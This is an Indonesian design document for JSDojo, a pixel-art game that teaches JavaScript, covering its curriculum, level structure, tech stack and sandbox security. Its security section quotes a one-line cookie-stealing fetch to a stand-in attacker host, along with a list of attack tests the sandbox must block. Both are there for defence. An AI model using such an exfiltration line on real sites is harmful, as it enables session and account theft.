# Desain — JSDojo v4.0

**Belajar JavaScript lewat game bertingkat, UI pixel art.**

Status: **DRAF — menunggu persetujuan** · Budget: **$0** · Versi 4.0

Menggantikan `PRD.md` v1.0 dan `docs/desain.md` v2.0, `docs/desain-v3.md` v3.0.
Ketiga dokumen lama disimpan sebagai catatan sejarah, bukan acuan.

---

## 1. Riwayat revisi, terus terang

| Versi | Isi | Kenapa diganti |
|---|---|---|
| v1.0 | 800 level, 8 tingkatan | Ditulis sebelum pemilik ditanya apa pun |
| v2.0 | 625 level, 25 tingkatan | Salah baca: dianggap "tingkatan = topik" |
| v3.0 | 450 level, 18 materi | Salah baca jawaban B2: dianggap "jangan buang apa pun" |
| **v4.0** | **425 level, 16 materi, 2 tingkatan** | Jawaban pemilik: **hanya materi yang wajib di MID** |

Pola kesalahannya sama di v2 dan v3: **saya menyimpulkan, bukan bertanya.** v4
ditulis hanya dari jawaban eksplisit pemilik.

---

## 2. Struktur: empat lapis

| Lapis | Arti | Jumlah |
|---|---|---|
| **Tingkatan** | Kemahiran pemain | **2** — PEMULA, MID |
| **Materi** | Topik yang dipelajari | **16** (8 per tingkatan) |
| **Tahap** | Blok kesulitan di dalam materi | 5–8 per materi |
| **Level** | Satu soal | 25–35 per materi |

```
JSDojo
├─ PEMULA .... 8 materi × 25 level = 200 level
│  └─ P1 "Variabel & tipe data"
│     ├─ Tahap 1 (level 1–3)    membuat variabel
│     ├─ ...
│     └─ Level 25               UJIAN materi
└─ MID ....... 8 materi, 225 level (jumlah per materi menyesuaikan)
```

**Tingkatan = kesulitan.** Naik dari PEMULA ke MID berarti soal makin sulit dan
bantuan makin sedikit — bukan pindah topik.

---

## 3. Tingkatan PEMULA — 200 level

**Tujuan akhir:** pemain bisa memakai JavaScript dasar — menulis program yang
menghitung, memilih, mengulang, dan mengolah data sederhana.

| # | Materi | Tahap nyata | Level | Isi |
|---|---|---|---|---|
| P1 | Variabel & tipe data | 8 | 25 | `let`, `const`, string, number, boolean, `null`, `undefined` |
| P2 | Operator | 7 | 25 | Aritmatika, pembanding (`==` vs `===`), logika `&& \|\| !` |
| P3 | Percabangan | 7 | 25 | `if`, `else`, `else if`, `switch` |
| P4 | Perulangan | 6 | 25 | `for`, `while`, `do...while`, `break`, `continue` |
| P5 | Fungsi dasar | 9 | 25 | Membuat, memanggil, parameter, argumen, `return`, scope dasar |
| P6 | Array dasar | 8 | 25 | Membuat, indeks, `.length`, `push`, `pop`, `shift`, `unshift` |
| P7 | Object dasar | 7 | 25 | Properti, titik vs kurung, object bersarang |
| P8 | **Ujian akhir PEMULA** | — | 25 | Gabungan P1–P7, tanpa petunjuk |

Catatan: `map`/`filter`/`reduce` **tidak** di PEMULA. `for` sudah cukup untuk
"JavaScript dasar", dan menaruhnya di PEMULA membuat MID kehilangan materi pembuka.

---

## 4. Tingkatan MID — 225 level

**Tujuan akhir:** pemain bisa membuat halaman web yang berinteraksi — menampilkan
data, merespons klik, mengambil data dari internet, dan menangani kegagalan.

| # | Materi | Tahap nyata | Level | Isi |
|---|---|---|---|---|
| M1 | Fungsi lanjutan & scope | 8 | 25 | `return` mendalam, scope, **arrow function** |
| M2 | Array & Object lanjutan | 9 | 25 | `map`, `filter`, `find`, `some`, `every`, `reduce`, `sort`, `Object.keys/values/entries` |
| M3 | DOM — memilih & mengubah | 10 | **35** | `querySelector`, `textContent`, `innerHTML`, `style`, `classList` |
| M4 | DOM — membuat & menghapus | 8 | 25 | `createElement`, `append`, `remove`, `insertBefore` |
| M5 | Event | 10 | **35** | `addEventListener`, klik, keyboard, form, validasi, bubbling |
| M6 | Async-1: Promise & `await` | 8 | **30** | Promise, `.then`, `.catch`, `async`/`await` |
| M7 | Async-2: `fetch`, JSON, error | 8 | 25 | `fetch`, `JSON.parse`/`stringify`, `try`/`catch`/`finally` |
| M8 | **Ujian akhir MID** | — | 25 | Gabungan M1–M7, tanpa petunjuk |

**Jumlah level menyesuaikan materi.** Materi luas (M3, M5, M6) mendapat 30–35
level; sisanya 25. Ini keputusan pemilik: pecah materi ditolak, penyesuaian level
diterima.

### 4.1 Yang TIDAK masuk MID, dan alasannya

Pemilik memilih **hanya yang wajib di MID**.

| Dibuang | Alasan |
|---|---|
| `closure` | Konsep sulit, jarang dibutuhkan sadar saat membuat halaman web |
| `localStorage` | Menyimpan data di browser bukan konsep baru setelah DOM |
| `Map` / `Set` | Array dan object sudah cukup untuk semua latihan MID |
| Modul `import`/`export` | Sandbox satu berkas — tidak bisa dijalankan, jadi tidak diajarkan |
| `class` | Object biasa sudah cukup; di atas MID |
| Rekursi | Tidak dibutuhkan untuk membuat halaman web |

### 4.2 Konsekuensi yang harus diterima

**1. M6 akan terasa lebih sulit.** Pola `for` + `setTimeout` biasanya dijelaskan
dengan closure. Tanpa closure, M6 hanya bisa mengajarkan `await` sebagai
"tunggu di sini" — tanpa menjelaskan kenapa.

**2. Pemain tidak bisa menyimpan data.** Tidak ada `localStorage`, jadi aplikasi
buatan pemain kehilangan data saat halaman ditutup. Bisa ditambahkan kelak sebagai
materi bonus tanpa mengubah struktur.

**3. Cakupan tetap "dasar sampai MID".** 425 level, bukan 450 seperti v3.

---

## 5. Struktur level di dalam satu materi

### 5.1 Tahap → level

| Tahap | Level | Isi |
|---|---|---|
| 1 | 1–3 | Kenalan: satu konsep, satu baris |
| 2 | 4–6 | Konsep kedua, konteks berbeda |
| 3 | 7–9 | Konsep ketiga |
| 4 | 10–12 | Konsep keempat |
| 5 | 13–15 | Konsep kelima |
| 6 | 16–18 | Konsep keenam + gabungan |
| 7 | 19–21 | Gabungan tiga konsep |
| 8 | 22–24 | Masalah beberapa langkah |
| Ujian | akhir | Tanpa petunjuk, menilai seluruh materi |

Materi dengan tahap nyata **<8** mengisi kekosongan dengan variasi konteks
(skor game, harga barang, nilai siswa) — bukan mengulang konsep yang sama.
Materi dengan tahap nyata **>8** (DOM, Event) mendapat level lebih banyak (§4).

### 5.2 Beda 25 level di PEMULA dan MID

| | PEMULA | MID |
|---|---|---|
| Level 1–3 | **Mengajarkan** konsep baru | **Mengingatkan** materi PEMULA |
| Panjang kode | 1–3 baris | 4–8 baris |
| Bantuan | Kode awal hampir lengkap | Hanya deskripsi hasil |
| Konsep digabung | 1 | 2–3 |
| Bentuk soal | "Isi bagian kosong" | "Buat hasil ini" |

Kalau di MID ada level yang mengajarkan dari nol, PEMULA dianggap gagal — dan itu
ditolak pagar kualitas (§8).

---

## 6. Cara menyusun soal (Cara 2 + 3)

### 6.1 Cara 3 menentukan bentuk soal

| Bantuan | Level | Pemain mengisi |
|---|---|---|
| Kode lengkap, satu nilai kosong | 1–3 | Satu angka/teks |
| Kode lengkap, satu nama kosong | 4–6 | Satu nama variabel |
| Setengah jadi | 7–12 | Satu baris penuh |
| Hanya komentar | 13–18 | Beberapa baris |
| Kosong, ada petunjuk | 19–24 | Seluruh solusi |
| Kosong, tanpa petunjuk | terakhir | Seluruh solusi, kasus baru |

### 6.2 Cara 2 menjadi pagar otomatis

| Sumbu | 0 | 1 | 2 | 3 |
|---|---|---|---|---|
| Jumlah langkah | 1 | 2–3 | 4–5 | 6+ |
| Bantuan | Hampir lengkap | Setengah | Komentar | Kosong |
| Konsep digabung | 1 | 2 | 3 | 4+ |
| Kebebasan cara | 1 cara | 2–3 cara | Banyak cara | Hasil akhir saja |

Skor maksimum 12. **Skor harus naik monoton** dalam satu materi — level yang
skornya turun ditolak tes (§8).

### 6.3 Contoh: P1 level 12

> `let harga = 5000` dan `let jumlah = 3`. Tampilkan total `harga * jumlah`
> sebagai `15000`. Kode awal hanya komentar.

Dua variabel, satu operasi, kode awal kosong. Ini **kalibrasi** — dipilih
pengembang karena pemilik tidak menentukan acuan; boleh dibantah.

---

## 7. Arsitektur teknis

### 7.1 TypeScript, bukan Rust

Pemilik menyebut Rust karena ingin cepat. **Rust tidak bisa jadi backend di
Vercel** — Vercel menjalankan Node.js/JavaScript, Rust hanya bisa hadir sebagai
WebAssembly di browser, dan di sana ia tidak mempercepat apa pun yang dikerjakan
aplikasi ini.

| Pekerjaan | Lokasi | Berat |
|---|---|---|
| Menjalankan kode pemain | Browser | puluhan baris |
| Memeriksa hasil | Browser | beberapa perbandingan |
| Memuat materi | Server | satu baca |
| Menyimpan progres | Server | satu tulis |

Yang butuh perhatian adalah **keamanan sandbox** — dicapai lewat desain, bukan
lewat bahasa.

### 7.2 Tumpukan

| Lapisan | Pilihan | Alasan |
|---|---|---|
| Kerangka | Next.js 16 + TypeScript | Sama seperti LaprakGen; deploy Vercel gratis |
| Gaya | Tailwind CSS | Cepat, konsisten |
| Database | PostgreSQL Neon (free) | 0,5 GB gratis |
| ORM | Prisma 7 | Pola sudah terbukti di LaprakGen |
| Auth | Auth.js v5 + Google | Pola sudah terbukti di LaprakGen |
| Sandbox | `<iframe sandbox="allow-scripts">` + Web Worker | Isolasi ganda (§9) |
| Editor | CodeMirror 6 | Ringan, sorot JS, gratis |

**Tidak dipakai:** Docker, Redis, layanan berbayar.

### 7.3 Model data

```prisma
model User {
  id        String    @id @default(cuid())
  email     String    @unique
  name      String?
  image     String?
  tingkatan Int       @default(1)   // 1 = PEMULA, 2 = MID
  xp        Int       @default(0)
  progres   Progres[]
}

model Materi {
  id        String  @id @default(cuid())
  tingkatan Int
  urutan    Int
  kode      String  @unique          // "P1", "M3"
  nama      String
  tujuan    String
  levels    Level[]
}

model Level {
  id          String  @id @default(cuid())
  materiId    String
  nomor       Int
  judul       String
  instruksi   String
  kodeAwal    String
  solusiAcuan String                 // WAJIB: dipakai tes §8
  pemeriksa   Json
  skor        Json
  petunjuk    String[]
  xp          Int     @default(10)
  materi      Materi  @relation(fields: [materiId], references: [id])
  @@unique([materiId, nomor])
}

model Progres {
  id          String   @id @default(cuid())
  userId      String
  levelId     String
  selesaiPada DateTime @default(now())
  user        User     @relation(fields: [userId], references: [id], onDelete: Cascade)
  level       Level    @relation(fields: [levelId], references: [id])
  @@unique([userId, levelId])
}
```

`pemeriksa` berbentuk **data**, bukan kode:

```json
{ "tipe": "console", "urutan": ["15000"] }
{ "tipe": "nilai", "nama": "total", "harapan": 15000 }
{ "tipe": "dom", "selektor": "#kotak", "harapan": { "warna": "biru", "lebar": 100 } }
```

Alasannya: bisa ditinjau dan diuji tanpa menjalankan apa pun, dan tidak bisa
menyelundupkan kode berbahaya ke server.

### 7.4 Rute

| Rute | Isi |
|---|---|
| `/` | Pembuka pixel art |
| `/tingkat` | Dua tingkatan + status |
| `/tingkat/[n]` | 8 materi + progres |
| `/materi/[kode]` | Daftar level materi |
| `/level/[id]` | Editor + target + pemeriksa |
| `/profil` | XP, tingkatan, progres |

---

## 8. Pagar kualitas level

Setiap level lulus **enam** tes sebelum masuk database:

| # | Tes | Gagal berarti |
|---|---|---|
| 1 | `solusiAcuan` **lulus** `pemeriksa` | Pemeriksanya salah, bukan pemainnya |
| 2 | 3 jawaban keliru wajar **gagal** | Pemeriksa terlalu longgar |
| 3 | `skor` naik dibanding level sebelumnya | Kesulitan tidak bertahap |
| 4 | `petunjuk` tepat 3, tidak kosong | Petunjuk tidak berguna |
| 5 | Level MID tidak mengajarkan materi PEMULA dari nol | PEMULA gagal |
| 6 | Level terakhir materi: petunjuk kosong di aplikasi | Ujian tidak boleh dibantu |

Tes 1 dan 2 yang paling penting. Tanpa keduanya, 425 level bisa semuanya salah
nilai tanpa ada yang menyadarinya.

---

## 9. Keamanan sandbox — bagian paling kritis

Kode pemain berjalan di **halaman yang sama** dengan sesi login. Tanpa isolasi:

```js
fetch("https://situs-penyerang.com/?c=" + document.cookie);
```

cukup untuk mencuri akun.

### Empat lapis

| Lapis | Cara | Mencegah |
|---|---|---|
| 1 | `<iframe sandbox="allow-scripts">` **tanpa** `allow-same-origin` | Akses cookie, localStorage, DOM induk |
| 2 | Kode di **Web Worker** | Halaman membeku saat loop tak berujung |
| 3 | CSP `connect-src 'none'` di iframe | Mengirim data keluar |
| 4 | Batas waktu **3 detik**, worker dimatikan paksa | Loop tak berujung |

Lapis 1 adalah kuncinya: tanpa `allow-same-origin`, iframe mendapat origin unik
dan tidak bisa membaca apa pun milik halaman induk.

### Tes serangan yang WAJIB lulus

| Serangan | Harapan |
|---|---|
| `document.cookie` | gagal, tidak merusak apa pun |
| `fetch("https://luar.com")` | diblokir |
| `while(true){}` | mati setelah 3 detik, UI tetap hidup |
| `parent.document` | ditolak |

**Dikerjakan sebelum konten.** Tanpa sandbox aman, 425 level tidak layak dibangun.

---

## 10. Keputusan yang diambil pengembang (boleh dibantah)

| Keputusan | Alasan |
|---|---|
| Nama **JSDojo** | Jawaban E1 pemilik |
| `class`, closure, `Map`/`Set`, modul di luar | Pemilik: "hanya yang wajib di MID" |
| Fungsi uji sandbox dikerjakan sebelum konten | Keamanan tidak bisa ditunda |
| Level terakhir materi = ujian tanpa petunjuk | Jawaban pemilik: materi ujian terpisah disetujui |
| Level tidak bisa dilompati | Jawaban D1 pemilik |
| Login ditawarkan setelah Level 5 | Jawaban D2 pemilik |
| Bahasa Indonesia, istilah kode tetap Inggris | Jawaban E2 pemilik |
| Kalibrasi P1 level 12 | Pemilik tidak menjawab C2 |
| Progres browser diunggah saat login | Tidak menghukum pemain yang mendaftar |

---

## 11. Tingkah laku pemain

| Aturan | Perilaku |
|---|---|
| Level berurutan | Level 6 terkunci sampai Level 5 selesai |
| Materi berurutan | P2 terkunci sampai P1 tuntas |
| Tingkatan berurutan | MID terkunci sampai P8 lulus |
| Belum login | Progres di localStorage; 5 level pertama bisa dimainkan |
| Login Google | Progres browser **diunggah** ke akun, lalu dihapus dari browser |
| Sudah login | Progres dari database; bisa dilanjutkan di perangkat lain |

---

## 12. UI — Sistem Desain Neo-Pixel (MENGIKAT)

Aturan tampilan **bukan** di dokumen ini. Acuan tunggalnya:
**`docs/sistem-desain-ui.md`**, diturunkan dari
`prd_panduan_sistem_desain_ui_pixel_art_tailwind_css.html`.

Ringkasnya:

1. **Proporsi 70/30** — 70% UI modern (font Plus Jakarta Sans, sudut membulat),
   30% titik pixel (Judul, logo, maskot, ikon).
2. **Palet terang**: canvas `#F8F8FA` + grid 20px, pink `#EC268F`, ink `#141115`.
   **Tidak ada palet gelap.**
3. **Font pixel hanya untuk judul dan badge**, tidak untuk paragraf.
4. **Bayangan keras** (`shadow-pixel-ink`), bukan blur.
5. **Maskot** hadir dan bisa diklik di setiap layar.
6. Umpan balik visual < 100 ms untuk setiap tombol.

Layar wajib: pembuka, peta tingkatan, peta materi, peta level, level, berhasil,
gagal, materi selesai, MID selesai, profil.

**Catatan revisi:** desain v1–v4 menulis "semua layar pixel art" dan melarang
sudut membulat. Itu **keliru** dan sudah diganti. Bila ada pertentangan, dokumen
`sistem-desain-ui.md` menang.

---

## 13. Pola penulisan level (agar 425 level mungkin)

Menulis 425 level satu per satu = ±110 jam. Tidak realistis untuk satu orang yang
sedang belajar.

**Resep:** satu level ditulis sebagai pola berparameter lalu direplikasi.

```
Resep: "hitung dan tampilkan"
Parameter: { namaVariabel, angkaAwal, angkaAkhir, operasi }
Hasil: 6 level berbeda dengan konteks berbeda
```

Target: **±70 resep × 6 variasi = 425 level.**

Yang ditinjau manusia adalah **resepnya** (±70), bukan 425 level. Yang berbeda
antar-variasi hanya angka dan nama.

---

## 14. Di luar cakupan

- HTML dan CSS (menyusul setelah JavaScript utuh)
- `class`, closure, `Map`/`Set`, modul, rekursi, `localStorage`
- Level buatan pengguna
- Menjalankan kode pengguna lain
- AI sebagai penilai
- Papan peringkat, lencana, pembayaran
- Aplikasi seluler native

---

## 15. Pertanyaan terbuka

1. **Nama aplikasi** — "JSDojo" sudah dipilih pemilik; berhenti di sini.
2. **Nama maskot** — belum ada; kosmetik, bisa diputuskan saat membangun UI.
